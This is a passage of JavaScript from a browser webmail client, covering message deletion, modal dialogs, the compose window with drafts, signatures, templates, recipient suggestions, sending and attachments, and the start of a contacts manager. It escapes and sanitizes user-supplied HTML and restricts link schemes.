        if (errorCode) { showToast('Delete failed: ' + describeProviderError(errorCode), 'error'); return; }
        bulkSelectedUids = {};
        var removedSet = {};
        uidList.forEach(function (uidText) { removedSet[String(uidText)] = true; });
        messageHeaders = messageHeaders.filter(function (header) { return !removedSet[header.uid]; });
        if (selectedMessage && removedSet[selectedMessage.headers.uid]) {
          selectedMessageUid = '';
          selectedMessage = null;
          var appRoot = byId('wmc-app');
          if (appRoot) appRoot.classList.remove('wmc-reading');
          resetReaderToEmpty('No message selected', 'Choose a message from the list to read it here.');
        }
        renderList();
        refreshFoldersQuietly();
        showToast(isTrashFolder ? 'Deleted permanently.' : 'Moved to Trash.', 'success');
      });
    };
    if (workspaceState.preferences.confirmBeforeDelete) {
      openConfirmModal({
        title: isTrashFolder ? 'Delete permanently?' : 'Move to Trash?',
        bodyHtml: '<p class="wmc-confirm-text">' + (isTrashFolder
          ? 'Permanently delete ' + uidList.length + ' message(s) from Trash? This cannot be undone.'
          : 'Move ' + uidList.length + ' message(s) to Trash?') + '</p>',
        confirmLabel: isTrashFolder ? 'Delete permanently' : 'Move to Trash',
        danger: true,
        onConfirm: runDelete
      });
    } else {
      runDelete();
    }
  }

  function closeMobileSidebar() {
    var appRoot = byId('wmc-app');
    if (appRoot) appRoot.classList.remove('wmc-sidebar-open');
    var overlay = byId('wmc-sidebar-overlay');
    if (overlay) overlay.hidden = true;
  }

  /* ── Generic modal system ───────────────────────────────── */
  function openModal(options) {
    var overlay = byId('wmc-modal-overlay');
    var titleElement = byId('wmc-modal-title');
    var bodyElement = byId('wmc-modal-body');
    var footElement = byId('wmc-modal-foot');
    if (!overlay || !bodyElement || !footElement) return;
    modalState = { kind: options.kind || 'custom', onClose: options.onClose || null };
    if (titleElement) titleElement.textContent = options.title || 'Dialog';
    bodyElement.innerHTML = options.bodyHtml || '';
    footElement.innerHTML = options.footerHtml || '';
    overlay.hidden = false;
    if (typeof options.onOpen === 'function') options.onOpen(bodyElement, footElement);
    var focusTarget = bodyElement.querySelector('input, select, textarea, button') || footElement.querySelector('button');
    if (focusTarget && typeof focusTarget.focus === 'function') {
      setTimeout(function () { try { focusTarget.focus(); } catch (error) { /* ignore */ } }, 30);
    }
  }

  function closeModal() {
    var overlay = byId('wmc-modal-overlay');
    if (!overlay || overlay.hidden) return;
    overlay.hidden = true;
    var pendingOnClose = modalState && modalState.onClose;
    modalState = null;
    var bodyElement = byId('wmc-modal-body');
    var footElement = byId('wmc-modal-foot');
    if (bodyElement) bodyElement.innerHTML = '';
    if (footElement) footElement.innerHTML = '';
    if (typeof pendingOnClose === 'function') pendingOnClose();
  }

  function isModalOpen() {
    var overlay = byId('wmc-modal-overlay');
    return !!(overlay && !overlay.hidden);
  }

  function openConfirmModal(options) {
    var confirmLabel = options.confirmLabel || 'Confirm';
    var cancelLabel = options.cancelLabel || 'Cancel';
    var confirmButtonClass = options.danger ? 'wmc-btn wmc-btn-danger' : 'wmc-btn wmc-btn-primary';
    openModal({
      kind: 'confirm',
      title: options.title || 'Confirm',
      bodyHtml: options.bodyHtml || '',
      footerHtml: '<button type="button" class="wmc-btn wmc-btn-ghost" data-modal-cancel="1">' + escapeHtmlText(cancelLabel) + '</button>' +
        '<button type="button" class="' + confirmButtonClass + '" data-modal-confirm="1">' + escapeHtmlText(confirmLabel) + '</button>',
      onOpen: function (modalBody, modalFoot) {
        var cancelButton = modalFoot.querySelector('[data-modal-cancel]');
        var confirmButton = modalFoot.querySelector('[data-modal-confirm]');
        if (cancelButton) cancelButton.addEventListener('click', closeModal);
        if (confirmButton) confirmButton.addEventListener('click', function () {
          var confirmCallback = options.onConfirm;
          closeModal();
          if (typeof confirmCallback === 'function') confirmCallback();
        });
      }
    });
  }

  function openInfoModal(options) {
    openModal({
      kind: 'info',
      title: options.title || 'Details',
      bodyHtml: options.bodyHtml || '',
      footerHtml: '<button type="button" class="wmc-btn wmc-btn-primary" data-modal-info-close="1">Close</button>',
      onOpen: function (modalBody, modalFoot) {
        var closeButton = modalFoot.querySelector('[data-modal-info-close]');
        if (closeButton) closeButton.addEventListener('click', closeModal);
      }
    });
  }

  function buildOptionsMarkup(optionValues, selectedValue) {
    return optionValues.map(function (optionValue) {
      return '<option value="' + escapeHtmlText(optionValue) + '"' + (optionValue === selectedValue ? ' selected' : '') + '>' + escapeHtmlText(optionValue) + '</option>';
    }).join('');
  }

  /* ── Compose ────────────────────────────────────────────── */
  function buildSignatureBlockHtml(signatureId) {
    if (!workspaceState || !signatureId) return '';
    var signature = workspaceState.signatures.find(function (candidate) { return candidate.id === signatureId; });
    if (!signature) return '';
    var sanitizedSignatureHtml = sanitizeEmailHtml(signature.content, { allowRemoteImages: false }).html;
    return '<div data-wmc-signature="1">' + sanitizedSignatureHtml + '</div>';
  }

  function populateComposeSignatureSelect() {
    var select = byId('wmc-compose-signature-select');
    if (!select || !workspaceState) return;
    select.innerHTML = '';
    var noneOption = document.createElement('option');
    noneOption.value = '';
    noneOption.textContent = 'No signature';
    select.appendChild(noneOption);
    workspaceState.signatures.forEach(function (signature) {
      var optionElement = document.createElement('option');
      optionElement.value = signature.id;
      optionElement.textContent = signature.name;
      if (composeState && composeState.signatureId === signature.id) optionElement.selected = true;
      select.appendChild(optionElement);
    });
    select.disabled = !permissions.canEdit;
  }

  function populateComposeTemplateSelect() {
    var select = byId('wmc-compose-template-select');
    if (!select || !workspaceState) return;
    select.innerHTML = '';
    var placeholderOption = document.createElement('option');
    placeholderOption.value = '';
    placeholderOption.textContent = 'Insert template…';
    select.appendChild(placeholderOption);
    workspaceState.templates.forEach(function (template) {
      var optionElement = document.createElement('option');
      optionElement.value = template.id;
      optionElement.textContent = template.name;
      if (composeState && composeState.templateId === template.id) optionElement.selected = true;
      select.appendChild(optionElement);
    });
    select.disabled = !permissions.canEdit;
  }

  function applySignatureSelection(signatureId) {
    if (!composeState) return;
    composeState.signatureId = signatureId || '';
    var editor = byId('wmc-compose-editor');
    if (!editor) return;
    var existingSignatureBlock = editor.querySelector('[data-wmc-signature]');
    if (existingSignatureBlock) existingSignatureBlock.parentNode.removeChild(existingSignatureBlock);
    if (signatureId) {
      var signatureBlockHtml = buildSignatureBlockHtml(signatureId);
      if (signatureBlockHtml) editor.insertAdjacentHTML('beforeend', signatureBlockHtml);
    }
    markComposeDirty();
  }

  function applyTemplateSelection(templateId) {
    if (!composeState || !templateId) return;
    var template = workspaceState.templates.find(function (candidate) { return candidate.id === templateId; });
    if (!template) return;
    composeState.templateId = templateId;
    var sanitizedTemplateHtml = sanitizeEmailHtml(template.bodyHtml, { allowRemoteImages: false }).html;
    var editor = byId('wmc-compose-editor');
    if (editor) editor.innerHTML = sanitizedTemplateHtml + buildSignatureBlockHtml(composeState.signatureId);
    var subjectInput = byId('wmc-compose-subject');
    if (subjectInput && !asTrimmedString(subjectInput.value)) subjectInput.value = template.subject;
    markComposeDirty();
  }

  function renderComposeAttachments() {
    var attachmentsBox = byId('wmc-compose-attachments');
    var attachmentList = byId('wmc-compose-attachment-list');
    if (!attachmentsBox || !attachmentList || !composeState) return;
    attachmentList.innerHTML = '';
    if (!composeState.attachments.length) { attachmentsBox.hidden = true; return; }
    attachmentsBox.hidden = false;
    composeState.attachments.forEach(function (attachment, attachmentIndex) {
      var chip = document.createElement('div');
      chip.className = 'wmc-attachment-chip';
      chip.innerHTML = '<span class="wmc-attachment-name" title="' + escapeHtmlText(attachment.name) + '">' + escapeHtmlText(attachment.name) + '</span>' +
        '<span class="wmc-attachment-size">' + escapeHtmlText(formatBytes(attachment.size)) + '</span>' +
        '<span class="wmc-attachment-actions"></span>';
      var actionsBox = chip.querySelector('.wmc-attachment-actions');
      var removeButton = document.createElement('button');
      removeButton.type = 'button';
      removeButton.className = 'wmc-btn wmc-btn-ghost wmc-btn-xs';
      removeButton.textContent = 'Remove';
      removeButton.addEventListener('click', function () {
        if (!composeState) return;
        composeState.attachments.splice(attachmentIndex, 1);
        renderComposeAttachments();
        markComposeDirty();
      });
      actionsBox.appendChild(removeButton);
      attachmentList.appendChild(chip);
    });
  }

  function setComposeNote(messageText, isError) {
    var note = byId('wmc-compose-note');
    if (!note) return;
    if (!messageText) { note.hidden = true; note.textContent = ''; return; }
    note.hidden = false;
    note.textContent = messageText;
    note.classList.toggle('wmc-compose-note-error', !!isError);
  }

  function updateComposeSendState() {
    if (!composeState) return;
    var sendButton = byId('wmc-compose-send-btn');
    var saveButton = byId('wmc-compose-save-btn');
    var discardButton = byId('wmc-compose-discard-btn');
    var attachButton = byId('wmc-compose-attach-btn');
    var profile = getActiveMailboxProfile();
    var providerId = profile ? profile.provider : '';
    var supportsSend = profile ? isProviderOperationSupported(providerId, 'sendMessage') : false;
    var canSend = permissions.canEdit && supportsSend && !composeState.sending;
    if (sendButton) {
      sendButton.disabled = !canSend;
      sendButton.textContent = composeState.sending ? 'Sending…' : 'Send';
      if (!permissions.canEdit) sendButton.title = 'Editing is disabled in this session';
      else if (!supportsSend) sendButton.title = capabilityUnavailableMessage(providerId, 'sendMessage');
      else sendButton.removeAttribute('title');
    }
    if (saveButton) saveButton.disabled = !permissions.canEdit || composeState.sending;
    if (discardButton) discardButton.disabled = !permissions.canEdit || composeState.sending;
    if (attachButton) attachButton.disabled = !permissions.canEdit || composeState.sending;
  }

  function hideAllSuggestions() {
    ['wmc-to-suggestions', 'wmc-cc-suggestions', 'wmc-bcc-suggestions'].forEach(function (elementId) {
      var suggestionElement = byId(elementId);
      if (suggestionElement) { suggestionElement.hidden = true; suggestionElement.innerHTML = ''; }
    });
  }

  function updateRecipientSuggestions(inputElementId, suggestionContainerId) {
    var inputElement = byId(inputElementId);
    var suggestionContainer = byId(suggestionContainerId);
    if (!inputElement || !suggestionContainer || !workspaceState) return;
    var rawValue = inputElement.value || '';
    var lastDelimiterIndex = Math.max(rawValue.lastIndexOf(','), rawValue.lastIndexOf(';'));
    var currentToken = rawValue.slice(lastDelimiterIndex + 1).trim().toLowerCase();
    if (!currentToken) { suggestionContainer.hidden = true; suggestionContainer.innerHTML = ''; return; }
    var alreadyTypedEmails = rawValue.split(/[,;]+/).map(function (token) { return token.trim().toLowerCase(); });
    var matches = [];
    workspaceState.contacts.forEach(function (contact) {
      (contact.emails || []).forEach(function (email) {
        var haystack = (contact.displayName + ' ' + email + ' ' + (contact.company || '')).toLowerCase();
        if (haystack.indexOf(currentToken) === -1) return;
        if (alreadyTypedEmails.indexOf(email) !== -1) return;
        matches.push({ displayName: contact.displayName, email: email, company: contact.company || '' });
      });
    });
    matches = matches.slice(0, 6);
    if (!matches.length) { suggestionContainer.hidden = true; suggestionContainer.innerHTML = ''; return; }
    suggestionContainer.innerHTML = '';
    matches.forEach(function (match) {
      var suggestionButton = document.createElement('button');
      suggestionButton.type = 'button';
      suggestionButton.className = 'wmc-suggestion';
      suggestionButton.innerHTML = '<span>' + escapeHtmlText(match.displayName) + '</span>' +
        '<span class="wmc-suggestion-email">' + escapeHtmlText(match.email) + (match.company ? ' - ' + escapeHtmlText(match.company) : '') + '</span>';
      suggestionButton.addEventListener('mousedown', function (event) { event.preventDefault(); });
      suggestionButton.addEventListener('click', function () {
        var prefix = lastDelimiterIndex === -1 ? '' : rawValue.slice(0, lastDelimiterIndex + 1) + ' ';
        inputElement.value = prefix + formatRecipientForInput({ name: match.displayName, email: match.email }) + ', ';
        suggestionContainer.hidden = true;
        suggestionContainer.innerHTML = '';
        inputElement.focus();
        markComposeDirty();
      });
      suggestionContainer.appendChild(suggestionButton);
    });
    suggestionContainer.hidden = false;
  }

  function markComposeDirty() {
    if (!composeState) return;
    composeState.isDirty = true;
    var draftStatus = byId('wmc-compose-draft-status');
    if (draftStatus) draftStatus.textContent = 'Unsaved changes';
    if (composeAutosaveTimerHandle) clearTimeout(composeAutosaveTimerHandle);
    composeAutosaveTimerHandle = setTimeout(function () {
      composeAutosaveTimerHandle = 0;
      if (!composeState || !composeState.isDirty || composeState.sending) return;
      saveComposeDraft(true);
    }, DEFAULT_COMPOSE_AUTOSAVE_DELAY_MS);
  }

  function readComposeFieldsFromDom() {
    var editor = byId('wmc-compose-editor');
    var bodyHtml = editor ? editor.innerHTML : '';
    var sanitizedBodyHtml = sanitizeEmailHtml(bodyHtml, { allowRemoteImages: false }).html;
    var userBodyText = '';
    if (editor) {
      var editorClone = editor.cloneNode(true);
      var signatureNodes = editorClone.querySelectorAll('[data-wmc-signature]');
      for (var signatureIndex = 0; signatureIndex < signatureNodes.length; signatureIndex += 1) {
        if (signatureNodes[signatureIndex].parentNode) signatureNodes[signatureIndex].parentNode.removeChild(signatureNodes[signatureIndex]);
      }
      userBodyText = htmlToPlainText(editorClone.innerHTML);
    }
    return {
      to: parseRecipientInput(byId('wmc-compose-to') ? byId('wmc-compose-to').value : '').valid,
      cc: parseRecipientInput(byId('wmc-compose-cc') ? byId('wmc-compose-cc').value : '').valid,
      bcc: parseRecipientInput(byId('wmc-compose-bcc') ? byId('wmc-compose-bcc').value : '').valid,
      subject: asTrimmedString(byId('wmc-compose-subject') ? byId('wmc-compose-subject').value : ''),
      bodyHtml: sanitizedBodyHtml,
      bodyText: htmlToPlainText(sanitizedBodyHtml),
      userBodyText: userBodyText,
      attachments: composeState ? composeState.attachments.slice() : []
    };
  }

  function composeFieldsHaveContent(fields) {
    return !!(fields.to.length || fields.cc.length || fields.bcc.length || fields.subject || fields.userBodyText || fields.attachments.length);
  }

  function saveComposeDraft(silent) {
    if (!composeState) return false;
    if (!permissions.canEdit) {
      if (!silent) showToast('Read-only session - drafts cannot be saved.', 'warning');
      return false;
    }
    var fields = readComposeFieldsFromDom();
    if (!composeFieldsHaveContent(fields)) {
      if (!silent) setComposeNote('Add a recipient, subject or message before saving a draft.', false);
      return false;
    }
    var draftBodyBytes = estimateWorkspaceBytes(fields.bodyHtml);
    if (draftBodyBytes > WORKSPACE_MAX_DRAFT_BYTES) {
      setComposeNote('This draft is too large (' + formatBytes(draftBodyBytes) + '). Delete some text or attachments (limit 100 KB per draft body).', true);
      return false;
    }
    var isNewDraft = !composeState.draftId;
    if (isNewDraft) {
      if (getActiveProfileDrafts().length >= WORKSPACE_MAX_DRAFTS) {
        setComposeNote('Draft limit reached (50 per mailbox). Send or delete an existing draft first.', true);
        return false;
      }
      composeState.draftId = generateId('draft');
    }
    var draftRecord = {
      id: composeState.draftId,
      mailboxProfileId: activeMailboxProfileId,
      to: fields.to,
      cc: fields.cc,
      bcc: fields.bcc,
      subject: fields.subject.slice(0, 250),
      bodyHtml: fields.bodyHtml,
      bodyText: fields.bodyText.slice(0, WORKSPACE_MAX_DRAFT_BYTES),
      attachments: fields.attachments,
      inReplyTo: composeState.inReplyTo || '',
      references: composeState.references || '',
      updatedAt: nowIsoString()
    };
    var changeSaved = runWorkspaceTransaction(function () {
      var existingIndex = workspaceState.drafts.findIndex(function (draft) { return draft.id === draftRecord.id; });
      if (existingIndex === -1) {
        workspaceState.drafts.unshift(draftRecord);
        if (workspaceState.drafts.length > WORKSPACE_MAX_DRAFTS) workspaceState.drafts = workspaceState.drafts.slice(0, WORKSPACE_MAX_DRAFTS);
      } else {
        workspaceState.drafts[existingIndex] = draftRecord;
      }
    });
    if (!changeSaved) {
      if (isNewDraft) composeState.draftId = '';
      return false;
    }
    composeState.isDirty = false;
    var draftStatus = byId('wmc-compose-draft-status');
    if (draftStatus) draftStatus.textContent = 'Draft saved ' + formatClockTime(draftRecord.updatedAt);
    if (!silent) {
      setComposeNote('', false);
      showToast('Draft saved.', 'success');
    }
    if (activeFolderRole === 'drafts') renderList();
    renderFolderList();
    return true;
  }

  function closeCompose() {
    if (composeAutosaveTimerHandle) {
      clearTimeout(composeAutosaveTimerHandle);
      composeAutosaveTimerHandle = 0;
    }
    composeState = null;
    var overlay = byId('wmc-compose-overlay');
    if (overlay) overlay.hidden = true;
    var editor = byId('wmc-compose-editor');
    if (editor) editor.innerHTML = '';
    setComposeNote('', false);
    hideAllSuggestions();
  }

  function discardCompose() {
    if (!composeState) return;
    var runDiscard = function () {
      if (composeState && composeState.draftId) {
        var draftIdToRemove = composeState.draftId;
        runWorkspaceTransaction(function () {
          workspaceState.drafts = workspaceState.drafts.filter(function (draft) { return draft.id !== draftIdToRemove; });
        });
      }
      closeCompose();
      if (activeFolderRole === 'drafts') renderList();
      renderFolderList();
      showToast('Draft discarded.', 'info');
    };
    openConfirmModal({
      title: 'Discard draft?',
      bodyHtml: '<p class="wmc-confirm-text">Discard this message? Unsaved changes and the saved draft will be removed.</p>',
      confirmLabel: 'Discard',
      danger: true,
      onConfirm: runDiscard
    });
  }

  function requestCloseCompose() {
    if (!composeState) return;
    if (composeState.sending) { showToast('Wait until sending finishes.', 'warning'); return; }
    var fields = readComposeFieldsFromDom();
    if (!composeFieldsHaveContent(fields)) {
      if (composeState.draftId) {
        var existingDraftId = composeState.draftId;
        runWorkspaceTransaction(function () {
          workspaceState.drafts = workspaceState.drafts.filter(function (draft) { return draft.id !== existingDraftId; });
        });
      }
      closeCompose();
      if (activeFolderRole === 'drafts') renderList();
      renderFolderList();
      return;
    }
    if (!composeState.isDirty && composeState.draftId) {
      closeCompose();
      return;
    }
    var saved = saveComposeDraft(true);
    if (saved) {
      showToast('Draft saved.', 'info');
      closeCompose();
      if (activeFolderRole === 'drafts') renderList();
      renderFolderList();
    }
  }

  function openCompose(options) {
    if (!permissions.canEdit) { showToast('Editing is disabled in this session.', 'warning'); return; }
    if (!workspaceState) return;
    var composeOptions = options || {};
    var identity = getActiveIdentity() || { fromName: 'Me', fromAddress: 'me@example.com', signatureId: '' };
    var mode = composeOptions.mode || 'new';
    var initialHtml = '';
    var initialTo = [];
    var initialCc = [];
    var initialBcc = [];
    var initialSubject = '';
    var inReplyTo = '';
    var references = '';
    var draftId = '';
    var initialAttachments = [];

    if (mode === 'draft') {
      var existingDraft = workspaceState.drafts.find(function (draft) {
        return draft.id === composeOptions.draftId && draft.mailboxProfileId === activeMailboxProfileId;
      });
      if (!existingDraft) { showToast('The draft could not be found.', 'error'); return; }
      draftId = existingDraft.id;
      initialTo = existingDraft.to;
      initialCc = existingDraft.cc;
      initialBcc = existingDraft.bcc;
      initialSubject = existingDraft.subject;
      initialHtml = existingDraft.bodyHtml;
      initialAttachments = cloneJson(existingDraft.attachments);
      inReplyTo = existingDraft.inReplyTo;
      references = existingDraft.references;
    } else if (composeOptions.message && (mode === 'reply' || mode === 'replyAll' || mode === 'forward')) {
      var sourceHeaders = composeOptions.message.headers;
      inReplyTo = sourceHeaders.messageId || '';
      references = (sourceHeaders.references ? sourceHeaders.references + ' ' : '') + (sourceHeaders.messageId || '');
      initialSubject = sourceHeaders.subject || '';
      var ownAddress = (identity.fromAddress || '').toLowerCase();
      var removeOwnAddress = function (recipient) {
        return recipient && recipient.email && recipient.email.toLowerCase() !== ownAddress;
      };
      if (mode === 'reply') {
        initialTo = [sourceHeaders.from];
        if (!/^re:/i.test(initialSubject)) initialSubject = 'Re: ' + initialSubject;
      } else if (mode === 'replyAll') {
        initialTo = [sourceHeaders.from].concat(sourceHeaders.to || []);
        initialCc = (sourceHeaders.cc || []).slice();
        if (!/^re:/i.test(initialSubject)) initialSubject = 'Re: ' + initialSubject;
      } else {
        initialTo = [];
        if (!/^fwd:/i.test(initialSubject)) initialSubject = 'Fwd: ' + initialSubject;
      }
      initialTo = initialTo.filter(removeOwnAddress);
      initialCc = initialCc.filter(removeOwnAddress);
      var quotedText = composeOptions.message.text || htmlToPlainText(composeOptions.message.html || '');
      var quotedBlock = '<blockquote>' +
        'From: ' + escapeHtmlText(sourceHeaders.from.name || '') + ' &lt;' + escapeHtmlText(sourceHeaders.from.email || '') + '&gt;<br>' +
        'Date: ' + escapeHtmlText(formatFullDate(sourceHeaders.date)) + '<br>' +
        'Subject: ' + escapeHtmlText(sourceHeaders.subject || '') + '<br><br>' +
        plainTextToSafeHtml(quotedText.slice(0, 4000)) + '</blockquote>';
      initialHtml = '<p><br></p><p><br></p>' + quotedBlock;
    }

    var preferredSignatureId = composeOptions.signatureId;
    if (preferredSignatureId === undefined) {
      var signatureAllowed = mode === 'new' || mode === 'draft' || workspaceState.preferences.signatureOnReply;
      preferredSignatureId = signatureAllowed ? getPreferredSignatureIdForIdentity(identity) : '';
    }

    composeState = {
      draftId: draftId,
      mode: mode,
      isDirty: false,
      sending: false,
      signatureId: preferredSignatureId || '',
      templateId: '',
      attachments: initialAttachments,
      inReplyTo: inReplyTo,
      references: references
    };

    byId('wmc-compose-to').value = formatRecipientListForInput(initialTo);
    byId('wmc-compose-cc').value = formatRecipientListForInput(initialCc);
    byId('wmc-compose-bcc').value = formatRecipientListForInput(initialBcc);
    byId('wmc-compose-subject').value = initialSubject;

    populateComposeSignatureSelect();
    populateComposeTemplateSelect();
    var sanitizedInitialHtml = sanitizeEmailHtml(initialHtml, { allowRemoteImages: false }).html;
    byId('wmc-compose-editor').innerHTML = sanitizedInitialHtml + buildSignatureBlockHtml(composeState.signatureId);

    var overlay = byId('wmc-compose-overlay');
    if (overlay) overlay.hidden = false;
    var titleElement = byId('wmc-compose-title');
    if (titleElement) {
      titleElement.textContent = mode === 'draft' ? 'Edit draft'
        : (mode === 'reply' ? 'Reply' : (mode === 'replyAll' ? 'Reply all' : (mode === 'forward' ? 'Forward' : 'New message')));
    }
    setComposeNote('', false);
    renderComposeAttachments();
    updateComposeSendState();
    var draftStatus = byId('wmc-compose-draft-status');
    if (draftStatus) draftStatus.textContent = mode === 'draft' ? 'Editing saved draft' : 'Not saved yet';
    hideAllSuggestions();
    var focusField = (mode === 'forward' || mode === 'new') ? byId('wmc-compose-to') : byId('wmc-compose-editor');
    if (focusField && typeof focusField.focus === 'function') {
      setTimeout(function () { try { focusField.focus(); } catch (error) { /* ignore */ } }, 40);
    }
  }

  function sendComposeMessage() {
    if (!composeState || composeState.sending) return;
    var profile = getActiveMailboxProfile();
    if (!profile) return;
    if (!permissions.canEdit) { showToast('Read-only session - sending is disabled.', 'warning'); return; }
    if (!isProviderOperationSupported(profile.provider, 'sendMessage')) {
      setComposeNote(capabilityUnavailableMessage(profile.provider, 'sendMessage') + ' The draft is kept locally.', true);
      return;
    }
    var toParse = parseRecipientInput(byId('wmc-compose-to').value);
    var ccParse = parseRecipientInput(byId('wmc-compose-cc').value);
    var bccParse = parseRecipientInput(byId('wmc-compose-bcc').value);
    var invalidTokens = toParse.invalid.concat(ccParse.invalid, bccParse.invalid);
    if (invalidTokens.length) {
      setComposeNote('Invalid email address: ' + invalidTokens.join(', '), true);
      return;
    }
    if (!toParse.valid.length && !ccParse.valid.length && !bccParse.valid.length) {
      setComposeNote('Add at least one recipient before sending.', true);
      return;
    }
    var fields = readComposeFieldsFromDom();
    if (fields.bodyHtml.length > 512 * 1024) {
      setComposeNote('The message body is too large to send.', true);
      return;
    }
    var identity = getActiveIdentity() || { fromName: 'Me', fromAddress: profile.accountName };
    var outgoingAttachments = composeState.attachments.map(function (attachment) {
      return { name: attachment.name, type: attachment.type, size: attachment.size, url: attachment.url };
    });
    composeState.sending = true;
    setComposeNote('', false);
    updateComposeSendState();
    providerCall(profile.provider, 'sendMessage', {
      connectionId: profile.connectionId,
      envelope: {
        fromName: identity.fromName || identity.fromAddress,
        fromAddress: identity.fromAddress || profile.accountName,
        to: toParse.valid,
        cc: ccParse.valid,
        bcc: bccParse.valid,
        subject: fields.subject || '(no subject)'
      },
      html: fields.bodyHtml,
      text: fields.bodyText,
      attachments: outgoingAttachments,
      inReplyTo: composeState.inReplyTo || '',
      references: composeState.references || ''
    }, function (errorCode) {
      if (!composeState) return;
      composeState.sending = false;
      updateComposeSendState();
      if (errorCode) {
        setComposeNote('Send failed: ' + describeProviderError(errorCode), true);
        showToast('Send failed: ' + describeProviderError(errorCode), 'error');
        return;
      }
      var sentDraftId = composeState.draftId;
      if (sentDraftId) {
        runWorkspaceTransaction(function () {
          workspaceState.drafts = workspaceState.drafts.filter(function (draft) { return draft.id !== sentDraftId; });
        });
      }
      closeCompose();
      renderFolderList();
      if (activeFolderRole === 'sent') loadMessages(true);
      else if (activeFolderRole === 'drafts') renderList();
      showToast('Message sent.', 'success');
      notifyHost('Message sent', 'success');
    });
  }

  function applyEditorCommand(commandName, commandValue) {
    if (!permissions.canEdit || !composeState) return;
    var editor = byId('wmc-compose-editor');
    if (!editor) return;
    editor.focus();
    try { document.execCommand(commandName, false, commandValue === undefined ? null : commandValue); } catch (error) { /* ignored */ }
    markComposeDirty();
  }

  function insertLinkInEditor() {
    if (!composeState || !permissions.canEdit) return;
    openModal({
      kind: 'link',
      title: 'Insert link',
      bodyHtml: '<div class="wmc-form-field"><label class="wmc-form-label" for="wmc-link-url-input">Link address (https, http, mailto or tel)</label>' +
        '<input id="wmc-link-url-input" class="wmc-input" type="url" placeholder="https://example.com" /></div>' +
        '<div class="wmc-form-field" style="margin-top:10px;"><label class="wmc-form-label" for="wmc-link-text-input">Link text (optional)</label>' +
        '<input id="wmc-link-text-input" class="wmc-input" type="text" placeholder="Example" /></div>',
      footerHtml: '<button type="button" class="wmc-btn wmc-btn-ghost" data-modal-cancel="1">Cancel</button>' +
        '<button type="button" class="wmc-btn wmc-btn-primary" data-modal-insert-link="1">Insert link</button>',
      onOpen: function (modalBody, modalFoot) {
        var cancelButton = modalFoot.querySelector('[data-modal-cancel]');
        if (cancelButton) cancelButton.addEventListener('click', closeModal);
        var insertButton = modalFoot.querySelector('[data-modal-insert-link]');
        if (insertButton) insertButton.addEventListener('click', function () {
          var urlValue = asTrimmedString(byId('wmc-link-url-input').value);
          var linkText = asTrimmedString(byId('wmc-link-text-input').value) || urlValue;
          if (!isSafeLinkUrl(urlValue)) {
            showToast('Use an http, https, mailto or tel address.', 'warning');
            return;
          }
          closeModal();
          var editor = byId('wmc-compose-editor');
          if (!editor) return;
          editor.focus();
          try {
            document.execCommand('insertHTML', false, '<a href="' + escapeHtmlText(urlValue) + '">' + escapeHtmlText(linkText) + '</a>');
          } catch (error) { /* ignored */ }
          markComposeDirty();
        });
      }
    });
  }

  function attachFilesToCompose() {
    if (!composeState || !permissions.canEdit) return;
    if (!window.tool || typeof window.tool.requestUpload !== 'function') {
      setComposeNote('File upload is not available in this session (allowUpload is off).', true);
      return;
    }
    try {
      window.tool.requestUpload('*', function (errorCode, uploadedFile) {
        if (!composeState) return;
        if (errorCode) { showToast('Upload failed: ' + describeProviderError(errorCode), 'error'); return; }
        if (!isPlainObject(uploadedFile) || !asTrimmedString(uploadedFile.url)) {
          showToast('Upload did not return a file URL.', 'error');
          return;
        }
        var uploadedSize = asNonNegativeNumber(uploadedFile.size, 0);
        if (uploadedSize > MAX_ATTACHMENT_BYTES) {
          showToast('The file is larger than 5 MB and was not attached.', 'warning');
          return;
        }
        if (composeState.attachments.length >= 20) {
          showToast('At most 20 attachments per message.', 'warning');
          return;
        }
        composeState.attachments.push({
          name: asTrimmedString(uploadedFile.name) || 'attachment',
          url: asTrimmedString(uploadedFile.url),
          size: uploadedSize,
          type: asTrimmedString(uploadedFile.type) || 'application/octet-stream'
        });
        renderComposeAttachments();
        markComposeDirty();
        showToast('Attached ' + (asTrimmedString(uploadedFile.name) || 'file') + '.', 'success');
      });
    } catch (error) {
      showToast('Upload could not be started.', 'error');
    }
  }

  /* ── Contacts module (workspace-level, no provider calls) ── */
  function openContactsModal() {
    contactsModalState = { view: 'list', editingContactId: '', searchQuery: '' };
    renderContactsModal();
  }

  function renderContactsModal() {
    if (contactsModalState.view === 'form') { renderContactForm(); return; }
    if (contactsModalState.view === 'import') { renderContactImport(); return; }
    if (contactsModalState.view === 'export') { renderContactExport(); return; }
    renderContactList();
  }

  function renderContactList() {
    var contacts = workspaceState.contacts;
    var rowsMarkup = contacts.map(function (contact) {
      var searchText = [contact.displayName, contact.firstName, contact.lastName, contact.emails.join(' '), contact.company, contact.jobTitle, contact.phone].join(' ').toLowerCase();
      return '<tr data-contact-row="1" data-contact-search="' + escapeHtmlText(searchText) + '">' +
        '<td><strong>' + escapeHtmlText(contact.displayName || '(no name)') + '</strong>' +
          (contact.jobTitle ? '<br><span class="wmc-hint">' + escapeHtmlText(contact.jobTitle) + '</span>' : '') + '</td>' +
        '<td>' + escapeHtmlText(contact.emails.join(', ') || '-') + '</td>' +
        '<td>' + escapeHtmlText(contact.company || '-') + '</td>' +
        '<td><span class="wmc-list-row-actions">' +
          (permissions.canEdit
            ? '<button type="button" class="wmc-btn wmc-btn-ghost wmc-btn-xs" data-contact-edit="' + escapeHtmlText(contact.id) + '">Edit</button>' +
              '<button type="button" class="wmc-btn wmc-btn-danger-ghost wmc-btn-xs" data-contact-delete="' + escapeHtmlText(contact.id) + '">Delete</button>'
            : '') +
        '</span></td></tr>';
    }).join('');
    var bodyHtml = '<div class="wmc-list-actions" style="margin-bottom:10px;">' +
        '<input type="search" class="wmc-input" id="wmc-contacts-search" placeholder="Search contacts" aria-label="Search contacts" value="' + escapeHtmlText(contactsModalState.searchQuery) + '" />' +
        (permissions.canEdit ? '<button type="button" class="wmc-btn wmc-btn-primary wmc-btn-sm" id="wmc-contact-add-btn">Add contact</button>' : '') +
        '<button type="button" class="wmc-btn wmc-btn-ghost wmc-btn-sm" id="wmc-contact-import-btn" title="Import contacts from CSV">Import</button>' +
        '<button type="button" class="wmc-btn wmc-btn-ghost wmc-btn-sm" id="wmc-contact-export-btn" title="Export contacts as CSV">Export</button>' +
      '</div>' +
      '<p class="wmc-section-hint">' + contacts.length + ' of ' + WORKSPACE_MAX_CONTACTS + ' contacts. Stored in the tool workspace value - no provider call.</p>' +
      (contacts.length
        ? '<table class="wmc-table"><thead><tr><th>Name</th><th>Email</th><th>Company</th><th></th></tr></thead><tbody>' + rowsMarkup + '</tbody></table>'
